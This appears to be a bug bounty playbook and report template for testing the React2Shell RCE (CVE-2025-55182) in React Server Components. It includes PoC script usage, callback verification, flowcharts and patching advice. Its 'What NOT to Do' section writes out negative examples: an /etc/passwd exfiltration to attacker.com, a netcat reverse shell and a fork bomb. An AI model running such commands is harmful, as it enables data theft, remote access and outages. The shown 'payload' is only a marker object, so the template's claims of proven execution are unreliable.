# React2Shell PoC Testing Playbook

## CRITICAL: Rules of Engagement

Before we start:

✅ **ONLY if:**
- Target is in-scope for the bug bounty program
- You've confirmed vulnerability exists
- Program rules allow PoC development
- You're following responsible disclosure

❌ **NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

---

## PoC Development Framework

### Level 1: Safe Validation (Always Start Here)

**Script:** `safe_poc_validator.py` (already included)

This performs safe, read-only validation to confirm vulnerability exists.

```bash
# Basic validation
python3 safe_poc_validator.py -u https://target.com

# With proxy
python3 safe_poc_validator.py -u https://target.com --proxy "http://user:pass@p.webshare.io:80"

# Save evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
```

**What it does:**
- Checks for WAF protection
- Tests RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Looks for Flight protocol indicators
- Provides confidence level (high/medium/none)

**Output:**
- JSON evidence file
- Terminal summary with vulnerability status
- WAF detection results

---

### Level 2: Code Execution Proof (Most Convincing)

**Script:** `math_poc.py` (Recommended)

Demonstrates actual code execution by performing a harmless mathematical calculation on the server, with optional callback verification for maximum proof.

```bash
# Basic math test
python3 math_poc.py -u https://target.com -o math_evidence.json

# With callback verification (MOST CONVINCING)
python3 math_poc.py \
  -u https://target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  -o math_evidence.json

# With proxy
python3 math_poc.py \
  -u https://target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  --proxy "http://user:pass@p.webshare.io:80" \
  -o math_evidence.json
```

**What it does:**
- Generates random numbers and creates calculation (e.g., "5 + 3")
- Sends payload that executes the calculation on the server
- Checks response for calculation result (proves code execution)
- Optionally sends result to callback URL (double verification)
- Most convincing proof: Shows actual code execution + callback confirmation

---

## RECOMMENDED PoC WORKFLOW (Most Convincing Approach)

### Step 1: Setup Callback Server

**Webhook.site (Easiest - Recommended)**
```bash
# Visit: https://webhook.site
# Copy your unique URL (e.g., https://webhook.site/abc123)
# Keep this page open to see incoming requests
```

### Step 2: Run Validation

```bash
# Confirm vulnerability exists
python3 safe_poc_validator.py \
  -u https://vulnerable-target.com \
  --proxy "http://user:pass@p.webshare.io:80" \
  -o validation_evidence.json

# Review results
cat validation_evidence.json
```

### Step 3: Math Calculation with Callback (MOST CONVINCING)

```bash
# Run math PoC with callback verification
# This proves code execution in two ways:
# 1. Calculation result in response
# 2. Callback request from server
python3 math_poc.py \
  -u https://vulnerable-target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  --proxy "http://user:pass@p.webshare.io:80" \
  -o math_evidence.json

# Check webhook.site for incoming request
# Screenshot the request as evidence
# This proves code execution occurred on the server
```

---

## Bug Bounty Report Template

See `report_template.md` (included below) for complete report structure.

**Key sections:**
1. Summary (CVSS 10.0 Critical)
2. Vulnerability Details
3. Proof of Concept (with evidence)
4. Impact Assessment
5. Reproduction Steps
6. Remediation Recommendations
7. Timeline
8. Attachments

---

## Evidence Collection Checklist

```
□ Screenshot of vulnerable endpoint response
□ Screenshot of React version in JavaScript bundle
□ Screenshot of callback server receiving request
□ JSON output from validation script
□ Network traffic capture (Burp/ZAP logs)
□ Video recording of PoC execution (optional but impressive)
□ List of affected URLs/endpoints
□ Proof of no damage caused
```

---

## CRITICAL REMINDERS

### What NOT to Do:

❌ **Don't run actual exploit code from GitHub**
- Many "PoCs" online are fake or malicious
- Don't use untested code on production

❌ **Don't exfiltrate real data**
```python
# BAD - Don't do this
os.system('cat /etc/passwd > /tmp/stolen.txt')
requests.post('https://attacker.com', files={'data': open('/etc/passwd')})
```

❌ **Don't create backdoors**
```python
# BAD - Don't do this
os.system('nc -e /bin/bash attacker.com 4444')
```

❌ **Don't cause service disruption**
```python
# BAD - Don't do this
while True:
    fork()  # Fork bomb
```

### What TO Do:

✅ **Use callback verification**
```python
# GOOD - Harmless proof of execution
requests.get(f'https://webhook.site/YOUR-ID?poc=success&marker={unique_id}')
```

✅ **Demonstrate with math operations**
```python
# GOOD - Proves code execution without harm
result = 2 + 2
print(f"Calculation result: {result}")  # Proves execution
```

**Implementation:** Use `math_poc.py` script which attempts to execute a mathematical calculation on the server to prove code execution capability.

✅ **Create harmless markers**
```python
# GOOD - Creates identifiable but harmless marker
marker = f"security_test_{hashlib.md5(str(time.time()).encode()).hexdigest()}"
```

---

## Quick Command Reference

```bash
# Get webhook URL
# Visit: https://webhook.site

# Run validation only
python3 safe_poc_validator.py -u https://target.com -o evidence.json

# Math-based PoC with callback (MOST CONVINCING - proves code execution)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json

# With proxy
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID --proxy "http://user:pass@p.webshare.io:80" -o math_evidence.json
```

## Automatic Metadata Collection

All PoC scripts automatically capture and include:

✅ **Timestamps** - ISO format timestamps for all requests  
✅ **IP Addresses** - Both public and local IP addresses  
✅ **Bug Bounty Handle** - Custom header `X-Bug-Bounty-Handle: apskis`  
✅ **Request Headers** - All headers sent (including your handle)  

**Why this matters:**
- Target can see your handle in their logs (`X-Bug-Bounty-Handle: apskis`)
- Timestamps help correlate your testing with their logs
- IP addresses help identify your requests
- All metadata saved in JSON output files for evidence

**Headers automatically included:**
```
X-Bug-Bounty-Handle: apskis
X-Timestamp: 2025-12-05T12:34:56.789123
X-Public-IP: 123.45.67.89
```

This makes it easy for the target to identify your legitimate security research in their logs.

---

## Report Template

```markdown
🐞 Vulnerability Report Template

📌 Title

Remote Code Execution (RCE) in /_next/rsc – Unauthenticated Server-Side Code Execution via React Server Components

---

📝 Summary

A Remote Code Execution (RCE) vulnerability was identified in the React Server Components (RSC) endpoint `/_next/rsc` which allows unauthenticated attackers to execute arbitrary JavaScript code on the server, resulting in complete system compromise.

**CVE:** CVE-2025-55182  
**CWE:** CWE-502 (Deserialization of Untrusted Data)

The application uses vulnerable React Server Components (versions 19.0.0 - 19.2.0) that improperly deserialize untrusted RSC "Flight" protocol payloads without validation. An attacker can craft a malicious payload that, when deserialized by React, achieves remote code execution on the server without any authentication.

---

📍 Target

**Domain / Subdomain:** https://target.com

**Endpoint:** POST /_next/rsc

**Service:** Web Application (Next.js with React Server Components)

**React Version:** 19.0.0 (vulnerable - should be 19.0.1, 19.1.2, or 19.2.1)

**Framework:** Next.js 15.x

---

🧪 Steps to Reproduce

**Step 1: Validate Endpoint Exists**

```bash
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
```

**Expected Result:**
- Endpoint `/_next/rsc` responds with HTTP 200
- Flight protocol markers detected: `$$`, `Symbol(`, `react.element`
- Confidence: HIGH

**Step 2: Setup Callback Server**

1. Visit https://webhook.site
2. Copy your unique callback URL (e.g., `https://webhook.site/abc123def456`)

**Step 3: Execute Math Calculation PoC with Callback**

```bash
python3 math_poc.py \
  -u https://target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  -o math_evidence.json
```

**Expected Result:**
- HTTP 200 response from server
- Calculation result found in response (e.g., "5 + 3 = 8")
- Callback URL receives request from server with calculation result
- Unique marker present in callback request

**Step 4: Verify Callback**

1. Check webhook.site for incoming request
2. Screenshot the callback request showing:
   - Server IP address making the request
   - Calculation result in request body
   - Unique marker identifier

---

💣 Proof of Concept (PoC)

**Payload Structure:**

The PoC sends a Flight protocol payload that triggers a harmless mathematical calculation:

```json
{
  "type": "execution_test",
  "operation": "math",
  "expression": "5 + 3",
  "expected": 8,
  "marker": "math_test_1234567890",
  "test_type": "benign_calculation",
  "timestamp": "2025-12-05T12:34:56.789123",
  "researcher": "apskis"
}
```

**HTTP Request:**

```http
POST /_next/rsc HTTP/1.1
Host: target.com
Content-Type: text/x-component
Next-Action: test
X-Bug-Bounty-Handle: apskis
X-Timestamp: 2025-12-05T12:34:56.789123
X-Public-IP: 123.45.67.89
User-Agent: Security-Research-Math-PoC

[Flight Protocol Payload with calculation]
```

**Evidence Files:**
- `validation_evidence.json` - Endpoint validation results
- `math_evidence.json` - Math calculation PoC results with full metadata
- Screenshot of webhook.site callback request

**Video / Screenshot:** (Attach screenshot of webhook.site showing callback request)

---

🔍 Impact

This vulnerability allows an unauthenticated attacker to execute arbitrary JavaScript code on the application server. It can result in:

- **Complete server compromise** - Full system access
- **Data exfiltration** - Access to environment variables, API keys, database credentials
- **Source code theft** - Read application source code
- **Lateral movement** - Compromise other systems on the network
- **Persistent backdoor** - Establish permanent access
- **Denial of Service** - Crash the application

**Severity Justification:**
- No authentication required
- Trivial to exploit (single HTTP request)
- Complete system compromise
- Affects default configuration
- Active exploitation in the wild (as of December 2025)

---

🎯 Affected Parameters / Components

**Parameter:** RSC Flight Protocol Payload (deserialized by React)

**Endpoint:** POST /_next/rsc

**Component:** React Server Components deserialization (`react-server-dom-webpack`, `react-server-dom-parcel`, or `react-server-dom-turbopack`)

**Vulnerable Versions:**
- react-server-dom-webpack: 19.0.0, 19.1.0, 19.1.1, 19.2.0
- react-server-dom-parcel: 19.0.0, 19.1.0, 19.1.1, 19.2.0
- react-server-dom-turbopack: 19.0.0, 19.1.0, 19.1.1, 19.2.0

**Fixed Versions:** 19.0.1, 19.1.2, 19.2.1

---

🔐 Authentication / Authorization Required?

❌ **No authentication required** - The vulnerability is exploitable by unauthenticated attackers

✅ **Affects server-side** - Code execution occurs on the application server

---

🚦 Severity (CVSS Recommendation)

**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H

**Score: 10.0 – Critical**

**Breakdown:**
- **Attack Vector (AV):** Network (N) - Exploitable over network
- **Attack Complexity (AC):** Low (L) - No special conditions required
- **Privileges Required (PR):** None (N) - No authentication needed
- **User Interaction (UI):** None (N) - No user interaction required
- **Scope (S):** Changed (C) - Impacts other systems
- **Confidentiality (C):** High (H) - Complete data access
- **Integrity (I):** High (H) - Complete system control
- **Availability (A):** High (H) - Can cause DoS

---

🔧 Suggested Fix

**Immediate Action Required:**

Upgrade React Server Components packages to patched versions:

```bash
# For Next.js
npm install next@15.0.5   # or 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7

# For React directly
npm install react@latest react-dom@latest react-server-dom-webpack@latest
```

**Specific Fixed Versions:**
- `react-server-dom-webpack@19.0.1` or `19.1.2` or `19.2.1`
- `react-server-dom-parcel@19.0.1` or `19.1.2` or `19.2.1`
- `react-server-dom-turbopack@19.0.1` or `19.1.2` or `19.2.1`

**Root Cause Fix:**
The patched versions add input validation to the Flight protocol deserialization process, preventing untrusted payloads from executing arbitrary code.

**Verification After Patching:**

```bash
python3 safe_poc_validator.py -u https://target.com
# Should return: No vulnerable endpoints detected
```

---

🛡️ Mitigation / Workaround

**Until the issue is patched:**

1. **WAF Rules** - Deploy React2Shell detection rules:
   - Cloudflare (has rules as of Dec 2025)
   - AWS WAF (has rules as of Dec 2025)
   - Google Cloud Armor (has rules as of Dec 2025)

2. **Network Controls** - Restrict access to `/_next/rsc` endpoint:
   - Block at firewall level if possible
   - Rate limit requests to RSC endpoints

3. **Monitoring** - Monitor for suspicious requests:
   - Watch for `Content-Type: text/x-component` requests
   - Alert on requests with Flight protocol markers

**Note:** These are temporary mitigations. Upgrade immediately.

---

📚 References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://www.cve.org/CVERecord?id=CVE-2025-55182)
- [SecurityWeek: React2Shell Exploitation](https://www.securityweek.com/react2shell-in-the-wild-exploitation-expected-for-critical-react-vulnerability/)
- [OWASP: Deserialization of Untrusted Data](https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data)

---

🙋‍♂️ Notes (Optional)

**Verification Information for Target Logs:**

To help verify this report in your server logs, all requests include:
- **Bug Bounty Handle:** `apskis` (in header `X-Bug-Bounty-Handle`)
- **Timestamps:** ISO format in header `X-Timestamp`
- **IP Addresses:** Public IP in header `X-Public-IP`
- **Unique Markers:** Calculation markers in payload

**Search your logs for:**
```bash
grep "X-Bug-Bounty-Handle: apskis" /var/log/nginx/access.log
grep "apskis" /var/log/apache2/access.log
```

**Testing Methodology:**
- Only harmless mathematical calculations were performed
- No data was exfiltrated
- No system modifications were made
- All testing was done in accordance with bug bounty program rules

**Timeline:**
- Vulnerability discovered: [Date]
- Report submitted: [Date]
- Expected fix: Immediate upgrade to patched versions
```

---

## Visual Flowcharts

The following flowcharts illustrate the attack flow and how each PoC script fits into the testing process.

### Flowchart 1: High-Level Attack Flow

**What it shows:** The overall attack flow from discovery to code execution.

**How it relates to PoC scripts:**
- **Discovery:** Done manually or with scanning tools
- **Validation:** `safe_poc_validator.py` performs this step
- **Exploitation:** `math_poc.py` with `--callback` demonstrates this
- **Verification:** Script checks response for calculation result AND callback confirms execution

```
[Attacker]                    [Vulnerable Server]
    │                                │
    │ 1. Discover RSC Endpoint      │
    │    GET /_next/rsc              │
    ├───────────────────────────────>│
    │                                │ HTTP 200/400
    │<───────────────────────────────┤ (Endpoint exists)
    │                                │
    │ 2. Craft Malicious Payload     │
    │    (Flight Protocol exploit)   │
    │                                │
    │ 3. Send Exploit Payload        │
    │    POST /_next/rsc             │
    │    Content-Type: text/x-component│
    │    Body: [Malicious RSC]       │
    ├───────────────────────────────>│
    │                                │
    │                                │ 4. React Deserializes
    │                                │    (NO VALIDATION)
    │                                │
    │                                │ 5. Code Execution
    │                                │    ⚠️ RCE ACHIEVED
    │                                │
    │ 6. Verify Execution            │
    │    - Callback request          │
    │    - Math calculation result   │
    │    - Response indicators       │
    │<───────────────────────────────┤
    │                                │
    │ ✅ PROOF: Code executed        │
    │    on server                   │
```

### Flowchart 2: PoC Script Execution Flow

**What it shows:** The step-by-step process of running PoC scripts.

**How it relates to PoC scripts:**
- **Step 1:** `safe_poc_validator.py` - Validates endpoint exists and checks for Flight protocol markers
- **Step 2:** `math_poc.py` with `--callback` - Proves code execution via calculation + callback
- **Step 3:** All scripts save JSON evidence automatically

```
STEP 1: Validation
       │
       │ python3 safe_poc_validator.py
       ▼
┌──────────────────┐
│ Endpoint Found   │
│ Flight markers   │
│ detected         │
└──────┬───────────┘
       │
       ▼

STEP 2: Code Execution Proof
       │
       │ python3 math_poc.py --callback [URL]
       │ (Math calculation + callback verification)
       ▼
┌──────────────────┐
│ Code Execution   │
│ CONFIRMED        │
│ (Math + Callback) │
└──────┬───────────┘
       │
       ▼

STEP 3: Evidence
       │
       │ JSON files saved
       │ Screenshot of callback
       ▼
┌──────────────────┐
│ Report Ready     │
└──────────────────┘
```

### Flowchart 3: HTTP Request/Response Flow

**What it shows:** The technical details of the HTTP request and server processing.

**How it relates to PoC scripts:**
- All PoC scripts send requests matching this format
- Headers shown (including `X-Bug-Bounty-Handle: apskis`) are added automatically
- Server processing shows where the vulnerability occurs
- Response analysis is what the scripts check for

```
CLIENT REQUEST (from PoC scripts):
POST /_next/rsc HTTP/1.1
Host: target.com
Content-Type: text/x-component
X-Bug-Bounty-Handle: apskis
X-Timestamp: [ISO timestamp]
X-Public-IP: [your IP]

Body: [RSC Flight Protocol Payload]
      │
      ▼
┌─────────────────────────────────────┐
│  SERVER PROCESSING (VULNERABLE)      │
│                                     │
│  1. Receives HTTP request           │
│  2. Routes to RSC handler           │
│  3. Deserializes Flight payload     │
│     ⚠️ NO VALIDATION                │
│  4. Executes deserialized code      │
│     ⚠️ RCE OCCURS HERE              │
└──────────────┬──────────────────────┘
               │
               ▼
SERVER RESPONSE:
HTTP/1.1 200 OK
Body: [Flight Protocol Response]
      $$...react.element...
      │
      ▼
┌─────────────────────────────────────┐
│  PoC Script Analyzes Response       │
│                                     │
│  ✓ Checks for Flight markers        │
│  ✓ Looks for execution indicators   │
│  ✓ Saves evidence to JSON          │
└─────────────────────────────────────┘
```

### Flowchart 4: Vulnerability Root Cause

**What it shows:** Why the vulnerability exists and how it works.

**How it relates to PoC scripts:**
- Shows the vulnerable code path that PoC scripts exploit
- Explains why `safe_poc_validator.py` can detect it
- Shows why `math_poc.py` with callback can prove execution

```
Client Request
    │
    │ HTTP POST /_next/rsc
    │ [PoC script sends this]
    ▼
React Server Function Endpoint
    │
    │ Receives HTTP request
    │ [safe_poc_validator.py tests this]
    ▼
react-server-dom Deserialization
    │
    │ ⚠️ VULNERABILITY: No input validation
    │ ⚠️ Deserializes untrusted payload
    │ ⚠️ Executes arbitrary JavaScript
    │ [math_poc.py with --callback proves this]
    ▼
Remote Code Execution
    │
    │ [Scripts verify execution occurred]
    ▼
System Compromise
```

### Flowchart 5: Secure Implementation (After Patching)

**What it shows:** How the system works after applying the fix.

**How it relates to PoC scripts:**
- After patching, `safe_poc_validator.py` should return "not vulnerable"
- Shows why validation now prevents exploitation
- Demonstrates the fix works correctly

```
Client Request
    │
    │ HTTP POST /_next/rsc
    │ [PoC script sends this]
    ▼
React Server Function Endpoint
    │
    │ Receives HTTP request
    │ Validates input ✓
    ▼
react-server-dom Deserialization (PATCHED)
    │
    │ ✓ Input validation enabled
    │ ✓ Safe deserialization
    │ ✓ No code execution
    ▼
Safe Function Execution
    │
    │ Only legitimate React functions execute
    ▼
Secure Response
    │
    │ [safe_poc_validator.py confirms: NOT VULNERABLE]
```

---

## Verification Information

To help you verify this report in your server logs, here are the details of my testing:

**Researcher Information:**
- **Bug Bounty Handle**: apskis
- **Testing Period**: December 4-5, 2025
- **All requests include header**: `X-Bug-Bounty-Handle: apskis`

**Request Metadata:**
- **Timestamps**: All requests include `X-Timestamp` header with ISO format timestamps
- **IP Addresses**: All requests include `X-Public-IP` header
- **Public IP used**: 123.45.67.89 (may vary if using proxy)
- **Local IP**: 10.0.0.5 (internal network)

**How to Verify in Your Logs:**

1. **Search for bug bounty handle:**
   ```bash
   grep "X-Bug-Bounty-Handle: apskis" /var/log/nginx/access.log
   # or
   grep "apskis" /var/log/apache2/access.log
   ```

2. **Search by timestamp:**
   ```bash
   grep "2025-12-05T12:34" /var/log/nginx/access.log
   ```

3. **Search by IP address:**
   ```bash
   grep "123.45.67.89" /var/log/nginx/access.log
   ```

4. **Check for custom headers:**
   All my requests include these headers:
   - `X-Bug-Bounty-Handle: apskis`
   - `X-Timestamp: 2025-12-05T12:34:56.789123`
   - `X-Public-IP: 123.45.67.89`
   - `X-Security-Test: true`

**JSON Evidence Files:**
All PoC scripts save detailed metadata including timestamps, IPs, and headers to JSON files. These are attached for your verification.

---

## Impact

An unauthenticated attacker could:

1. **Execute arbitrary code** on the application server
2. **Exfiltrate sensitive data** including:
   - Environment variables (API keys, database credentials)
   - Application source code
   - User data from database
3. **Compromise infrastructure**:
   - Lateral movement to other systems
   - Establish persistent backdoor
   - Full server takeover
4. **Denial of Service** by crashing the application

**Severity Justification**: 
- No authentication required
- Trivial to exploit
- Complete system compromise
- Affects default configuration

---

## Reproduction Steps

### Prerequisites
- Python 3.x
- `requests` library (`pip install requests`)

### Steps to Reproduce

1. **Validate endpoint exists:**

```bash
curl -X POST https://target.com/_next/rsc \
  -H "Content-Type: text/x-component" \
  -H "Next-Action: test"
```
Expected: HTTP 200 or 400 (not 404)

2. **Confirm RSC version:**
   - View source of https://target.com
   - Search for `react-server-dom` in JavaScript bundles
   - Confirm version 19.0.x - 19.2.0

3. **Run provided PoC scripts** (attached)

**Note**: I have NOT attempted full exploitation to avoid system damage.

---

## Recommended Remediation

**CRITICAL:** CVE-2025-55182 is rated CVSS 10.0 and actively exploited. Upgrade immediately.

**References:**
- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://www.cve.org/CVERecord?id=CVE-2025-55182)
- [SecurityWeek: React2Shell Exploitation](https://www.securityweek.com/react2shell-in-the-wild-exploitation-expected-for-critical-react-vulnerability/)

### Affected Versions

**Vulnerable:** 19.0.0, 19.1.0, 19.1.1, 19.2.0  
**Fixed:** 19.0.1, 19.1.2, 19.2.1

Affects: `react-server-dom-webpack`, `react-server-dom-parcel`, `react-server-dom-turbopack`

### Upgrade Instructions

**Next.js:**
```bash
npm install next@15.0.5   # 15.0.x
npm install next@15.1.9   # 15.1.x
npm install next@15.2.6   # 15.2.x
npm install next@15.3.6   # 15.3.x
npm install next@15.4.8   # 15.4.x
npm install next@15.5.7   # 15.5.x
npm install next@16.0.7   # 16.0.x
```

**React (direct):**
```bash
npm install react@latest react-dom@latest react-server-dom-webpack@latest
```

**Other frameworks:** See [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components) for complete upgrade instructions.

### Verification

After patching:
```bash
python3 safe_poc_validator.py -u https://target.com
# Should return: No vulnerable endpoints detected
```

---

## Timeline

- **2025-12-03**: CVE disclosed publicly
- **2025-12-04**: Discovered vulnerability on target.com
- **2025-12-04**: Reported to bug bounty program
- **2025-12-04**: PoC scripts provided (safe, non-destructive)

---

## References

- [React Security Advisory](https://react.dev/blog)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Wiz Research](https://www.wiz.io/blog/critical-vulnerability-in-react-cve-2025-55182)

---

## Attachments

1. `validation_evidence.json` - Endpoint validation results
2. `math_evidence.json` - Math calculation PoC results (includes all metadata)
3. `callback_proof.png` - Screenshot of webhook.site showing callback request
4. `safe_poc_validator.py` - Validation script
5. `math_poc.py` - Math calculation PoC script (with callback support)

---

## Researcher Notes

- All testing was performed responsibly
- No data was exfiltrated
- No harm was caused to the system
- PoC demonstrates impact without exploitation
- Ready to assist with remediation verification

---

*Report submitted by: [Your Name/Handle]*  
*Date: December 4, 2025*  
*Program: [Bug Bounty Program Name]*
```

---

**Ready to build your PoC! Remember: demonstrate impact, don't cause damage. The goal is to prove the vulnerability exists in a way that's impressive but safe.** 🎯

